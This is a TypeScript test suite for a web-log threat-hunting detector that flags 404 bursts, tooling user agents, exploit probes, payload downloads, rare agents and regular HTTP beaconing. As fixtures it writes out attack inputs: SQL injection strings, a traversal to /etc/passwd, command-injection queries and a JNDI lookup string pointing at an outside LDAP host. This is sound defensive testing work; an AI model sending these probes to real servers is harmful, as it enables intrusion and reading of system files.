import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { DatabaseSync } from 'node:sqlite';
import { huntWeb } from '../hunts.js';
import { openDb, createDataset } from '../store.js';

function withTempDb(fn: (db: DatabaseSync, ds: number) => void): void {
  const dir = mkdtempSync(join(tmpdir(), 'th-web-'));
  const db = openDb(join(dir, 'test.db'));
  try {
    const ds = createDataset(db, 't1', 'events1', 'events').id;
    fn(db, ds);
  } finally {
    db.close();
    rmSync(dir, { recursive: true, force: true, maxRetries: 3 });
  }
}

type EvRow = Partial<Record<'ts' | 'src_ip' | 'dst_ip' | 'dst_port' | 'method' | 'uri' | 'status' | 'user_agent', number | string | null>>;

const insertEvent = (db: DatabaseSync, datasetId: number, row: EvRow): void => {
  db.prepare('INSERT INTO events (dataset_id, ts, src_ip, dst_ip, dst_port, method, uri, status, user_agent) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)').run(
    datasetId,
    row.ts ?? null, row.src_ip ?? null, row.dst_ip ?? null, row.dst_port ?? null,
    row.method ?? null, row.uri ?? null, row.status ?? null, row.user_agent ?? null,
  );
};

const httpEvent = (db: DatabaseSync, ds: number, src: string, uri: string, status: number, ua: string | null, dst = '10.0.0.2'): void => {
  insertEvent(db, ds, { ts: 1000, src_ip: src, dst_ip: dst, dst_port: 80, method: 'GET', uri, status, user_agent: ua });
};

test('404-burst: a source with enough 404s is flagged with samples and scaling', () => {
  withTempDb((db, ds) => {
    for (let i = 0; i < 22; i++) httpEvent(db, ds, '10.0.0.5', `/wp-${i}.php`, 404, 'Mozilla/5.0 (Windows NT 10.0)');
    for (let i = 0; i < 19; i++) httpEvent(db, ds, '10.0.0.6', `/a-${i}.php`, 404, 'Mozilla/5.0 (Windows NT 10.0)');
    const r = huntWeb(db, ds, { min404: 20 });
    const burst = r.filter((f) => f.kind === '404-burst');
    assert.equal(burst.length, 1);
    assert.equal(burst[0].src_ip, '10.0.0.5');
    assert.equal(burst[0].conns, 22);
    assert.equal(burst[0].score, 55);
    assert.ok(burst[0].samples.length > 0 && burst[0].samples.length <= 3);
    assert.ok(burst[0].detail.includes('404'));
  });
});

test('404-burst score scales with volume', () => {
  withTempDb((db, ds) => {
    for (let i = 0; i < 60; i++) httpEvent(db, ds, '10.0.0.7', `/s-${i}.php`, 404, null);
    const burst = huntWeb(db, ds, { min404: 20 }).find((f) => f.kind === '404-burst');
    assert.ok(burst);
    assert.equal(burst.score, 65);
  });
});

test('suspicious-ua: tooling agents flagged, browsers and normal traffic not', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/api/x', 200, 'curl/8.0.1');
    httpEvent(db, ds, '10.0.0.5', '/api/y', 200, 'curl/8.0.1');
    httpEvent(db, ds, '10.0.0.5', '/api/z', 200, 'python-requests/2.31');
    httpEvent(db, ds, '10.0.0.6', '/page', 200, 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0');
    httpEvent(db, ds, '10.0.0.8', '/p', 200, null); // empty UA is its own signal (the dataset has real UAs to contrast)
    const r = huntWeb(db, ds);
    const uas = r.filter((f) => f.kind === 'suspicious-ua');
    assert.equal(uas.length, 3); // (src, ua) groups: .5+curl, .5+python-requests, .8+empty
    const curl = uas.find((f) => (f.detail ?? '').includes('curl'));
    assert.ok(curl);
    assert.equal(curl.src_ip, '10.0.0.5');
    assert.equal(curl.conns, 2);
    assert.equal(curl.score, 50);
    assert.ok(uas.some((f) => f.src_ip === '10.0.0.8'));
    assert.ok(!uas.some((f) => f.src_ip === '10.0.0.6'));
  });
});

test('suspicious-ua: a dataset with no user-agents at all is not flagged (nothing to contrast)', () => {
  withTempDb((db, ds) => {
    for (let i = 0; i < 5; i++) httpEvent(db, ds, '10.0.0.5', `/p${i}`, 200, null);
    httpEvent(db, ds, '10.0.0.6', '/p', 200, '');
    const r = huntWeb(db, ds);
    assert.ok(!r.some((f) => f.kind === 'suspicious-ua'));
  });
});

test('exploit-pattern: bare product words in ordinary paths are not flagged', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.6', '/powershell-cheatsheet.html', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.6', '/docs/uname-and-uname-utilities', 200, 'Mozilla/5.0');
    assert.ok(!huntWeb(db, ds).some((f) => f.kind === 'exploit-pattern'));
  });
});

test('exploit-pattern: sqli probes pinned (encoded union select, quote-or-equals)', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/search?q=union%20select%20password', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.5', "/login?u=admin' or '1'='1", 200, 'Mozilla/5.0');
    const ex = huntWeb(db, ds).filter((f) => f.kind === 'exploit-pattern');
    // same (src, dst, tag) -> one finding, both probe uris as samples
    assert.equal(ex.length, 1);
    assert.equal(ex[0].conns, 2);
    assert.equal(ex[0].samples.length, 2);
    assert.ok(ex[0].detail.includes('sqli-probe'));
  });
});

test('exploit-pattern: traversal, cmd injection and jndi flagged at 90', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/index.php?cmd=whoami', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.5', '/..%2f..%2fetc/passwd', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.9', '/api/${jndi:ldap://203.0.113.9}', 200, 'Mozilla/5.0');
    httpEvent(db, ds, '10.0.0.6', '/normal/page?q=1', 200, 'Mozilla/5.0');
    const r = huntWeb(db, ds);
    const ex = r.filter((f) => f.kind === 'exploit-pattern');
    assert.equal(ex.length, 3);
    assert.ok(ex.every((f) => f.score === 90));
    assert.ok(ex.some((f) => f.src_ip === '10.0.0.9' && f.samples[0].includes('jndi')));
    assert.ok(!r.some((f) => f.src_ip === '10.0.0.6'));
  });
});

test('limit caps the ranked list', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/x?cmd=id', 200, null);
    httpEvent(db, ds, '10.0.0.6', '/y?cmd=id', 200, null);
    httpEvent(db, ds, '10.0.0.7', '/z?exec=uname', 200, null);
    const r = huntWeb(db, ds, { limit: 2 });
    assert.equal(r.length, 2);
    assert.equal(r[0].score, 90);
  });
});

test('datasets without http events come back empty', () => {
  withTempDb((db, ds) => {
    insertEvent(db, ds, { ts: 1000, src_ip: '10.0.0.5', dst_ip: '10.0.0.2', dst_port: 445 });
    assert.deepEqual(huntWeb(db, ds), []);
  });
});

// ---------- download-uri ----------

test('download-uri: root-level archive with tooling UA scores 90', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/payload.zip', 200, 'curl/8.0.1', '198.51.100.10');
    const d = huntWeb(db, ds).find((f) => f.kind === 'download-uri');
    assert.ok(d, 'root-level zip should be flagged');
    assert.equal(d.src_ip, '10.0.0.5');
    assert.equal(d.dst_ip, '198.51.100.10');
    assert.equal(d.score, 90);
    assert.equal(d.conns, 1);
    assert.ok(d.samples.includes('/payload.zip'));
    assert.ok(d.detail.includes('zip'));
  });
});

test('download-uri: path depth and UA drive the score tier', () => {
  withTempDb((db, ds) => {
    const browser = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    httpEvent(db, ds, '10.0.0.5', '/pub/software/tools/collector.msi', 200, browser); // deep + browser -> 60
    httpEvent(db, ds, '10.0.0.6', '/update.exe', 200, browser); // root + browser -> 80
    const r = huntWeb(db, ds).filter((f) => f.kind === 'download-uri');
    assert.equal(r.length, 2);
    assert.equal(r.find((f) => f.src_ip === '10.0.0.5')?.score, 60);
    assert.equal(r.find((f) => f.src_ip === '10.0.0.6')?.score, 80);
  });
});

test('download-uri: query strings and case do not hide the extension; non-payload files and 404s are not flagged', () => {
  withTempDb((db, ds) => {
    const browser = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    httpEvent(db, ds, '10.0.0.5', '/dl/Tool.ZIP?v=2&mirror=eu', 200, browser);
    httpEvent(db, ds, '10.0.0.5', '/downloads/page.html', 200, browser);
    httpEvent(db, ds, '10.0.0.5', '/api/data.json', 200, browser);
    httpEvent(db, ds, '10.0.0.5', '/search.php', 200, browser);
    httpEvent(db, ds, '10.0.0.5', '/missing.exe', 404, browser);
    const d = huntWeb(db, ds).filter((f) => f.kind === 'download-uri');
    assert.equal(d.length, 1);
    assert.ok(d[0].samples.includes('/dl/Tool.ZIP?v=2&mirror=eu'));
  });
});

test('download-uri: same src/dst aggregates into one finding with the best score', () => {
  withTempDb((db, ds) => {
    httpEvent(db, ds, '10.0.0.5', '/a/payload.rar', 200, 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0');
    httpEvent(db, ds, '10.0.0.5', '/stage2.exe', 200, null); // null UA + root -> 90 when real UAs exist elsewhere
    httpEvent(db, ds, '10.0.0.6', '/page', 200, 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0');
    const d = huntWeb(db, ds).find((f) => f.kind === 'download-uri');
    assert.ok(d);
    assert.equal(d.conns, 2);
    assert.equal(d.samples.length, 2);
    assert.equal(d.score, 90); // max of 60 and 90
    assert.ok(d.detail.includes('exe') && d.detail.includes('rar'));
  });
});

// ---------- rare-ua ----------

test('rare-ua: unique non-browser agent flagged when 3+ hosts use standard browsers', () => {
  withTempDb((db, ds) => {
    const browser = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    httpEvent(db, ds, '10.0.0.5', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.6', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.7', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.9', '/p', 200, 'InternalUpdater/1.2');
    httpEvent(db, ds, '10.0.0.9', '/q', 200, 'InternalUpdater/1.2');
    const r = huntWeb(db, ds).filter((f) => f.kind === 'rare-ua');
    assert.equal(r.length, 1);
    assert.equal(r[0].src_ip, '10.0.0.9');
    assert.equal(r[0].conns, 2);
    assert.equal(r[0].score, 45);
    assert.ok(r[0].detail.includes('InternalUpdater/1.2'));
  });
});

test('rare-ua: one-off agents, thin contrast, shared agents and tooling are not flagged', () => {
  withTempDb((db, ds) => {
    const browser = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    // n=1 rare agent -> noise
    httpEvent(db, ds, '10.0.0.5', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.6', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.7', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.9', '/p', 200, 'OneOffAgent/0.1');
    // tooling from a single host belongs to suspicious-ua, not rare-ua
    httpEvent(db, ds, '10.0.0.9', '/p2', 200, 'curl/8.0.1');
    const r = huntWeb(db, ds);
    assert.ok(!r.some((f) => f.kind === 'rare-ua'));
    assert.ok(r.some((f) => f.kind === 'suspicious-ua' && f.src_ip === '10.0.0.9'));
  });
});

test('rare-ua: needs 3+ browser hosts for contrast', () => {
  withTempDb((db, ds) => {
    const browser = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    httpEvent(db, ds, '10.0.0.5', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.6', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.9', '/p', 200, 'InternalUpdater/1.2');
    httpEvent(db, ds, '10.0.0.9', '/q', 200, 'InternalUpdater/1.2');
    assert.ok(!huntWeb(db, ds).some((f) => f.kind === 'rare-ua'));
  });
});

test('rare-ua: all-browser dataset stays clean', () => {
  withTempDb((db, ds) => {
    const browser = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    const edge = 'Mozilla/5.0 (Windows NT 10.0) Edge/120.0';
    httpEvent(db, ds, '10.0.0.5', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.6', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.7', '/p', 200, browser);
    httpEvent(db, ds, '10.0.0.8', '/p', 200, edge);
    assert.ok(!huntWeb(db, ds).some((f) => f.kind === 'rare-ua'));
  });
});

const beaconEvent = (db: DatabaseSync, ds: number, src: string, dst: string, uri: string, ts: number, ua: string | null): void => {
  insertEvent(db, ds, { ts, src_ip: src, dst_ip: dst, dst_port: 80, method: 'GET', uri, status: 200, user_agent: ua });
};

test('http-c2: regular-interval check-ins to one uri are flagged, tight jitter scores higher', () => {
  withTempDb((db, ds) => {
    const ua = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    for (let i = 0; i < 24; i++) beaconEvent(db, ds, '10.0.0.5', '203.0.113.9', '/gate.php', 1_700_000_000_000 + i * 30_000 + (i % 2 ? 1_500 : -1_500), ua);
    const f = huntWeb(db, ds).find((x) => x.kind === 'http-c2');
    assert.ok(f);
    assert.equal(f.src_ip, '10.0.0.5');
    assert.equal(f.dst_ip, '203.0.113.9');
    assert.equal(f.conns, 24);
    assert.equal(f.score, 85); // cv ~0.05 -> tight-jitter bonus
    assert.ok(f.samples.includes('/gate.php'));
    assert.ok(/every ~33s/.test(f.detail)); // deltas alternate 33s/27s -> median 33s
  });
});

test('http-c2: loose-but-regular jitter still flags at base score', () => {
  withTempDb((db, ds) => {
    const ua = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    const intervals = [20_000, 45_000];
    let t = 1_700_000_000_000;
    for (let i = 0; i < 24; i++) { beaconEvent(db, ds, '10.0.0.5', '203.0.113.9', '/checkin', t, ua); t += intervals[i % 2]; }
    const f = huntWeb(db, ds).find((x) => x.kind === 'http-c2');
    assert.ok(f);
    assert.equal(f.score, 70); // cv ~0.38 -> in gate, no tight bonus
  });
});

test('http-c2 negatives: low volume, same-second bursts and irregular timing stay clean', () => {
  withTempDb((db, ds) => {
    const ua = 'Mozilla/5.0 (Windows NT 10.0) Chrome/120.0';
    for (let i = 0; i < 12; i++) beaconEvent(db, ds, '10.0.0.5', '203.0.113.9', '/low', 1_700_000_000_000 + i * 30_000, ua);
    for (let i = 0; i < 24; i++) beaconEvent(db, ds, '10.0.0.6', '203.0.113.9', '/burst', 1_700_000_000_500 + i * 10, ua);
    const gaps = [5_000, 300_000, 30_000, 120_000];
    for (let i = 0, t = 1_700_000_000_000; i < 24; i++, t += gaps[i % 4]) beaconEvent(db, ds, '10.0.0.7', '203.0.113.9', '/erratic', t, ua);
    assert.ok(!huntWeb(db, ds).some((f) => f.kind === 'http-c2'));
  });
});
